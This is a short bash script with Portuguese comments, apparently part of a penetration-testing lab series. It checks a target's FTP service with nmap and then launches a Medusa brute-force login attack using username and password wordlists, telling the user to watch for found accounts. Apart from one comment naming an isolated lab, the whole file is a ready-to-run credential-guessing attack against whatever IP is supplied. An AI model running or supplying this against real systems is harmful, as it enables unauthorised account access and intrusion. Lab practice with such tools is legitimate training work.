#!/usr/bin/env bash
# Cenário 1: força bruta em FTP com Medusa (ambiente de laboratório isolado).
# Uso: ./01-ftp-medusa.sh <IP_DO_ALVO>
set -euo pipefail
ALVO="${1:?Informe o IP do alvo, ex.: ./01-ftp-medusa.sh 192.168.56.104}"
DIR="$(dirname "$0")/.."

echo "[*] Confirmando o serviço FTP em $ALVO..."
nmap -p 21 -sV "$ALVO"

echo "[*] Iniciando a força bruta no FTP..."
medusa -h "$ALVO" \
  -U "$DIR/wordlists/usuarios.txt" \
  -P "$DIR/wordlists/senhas.txt" \
  -M ftp -t 4
# Procure por linhas "ACCOUNT FOUND" na saída.
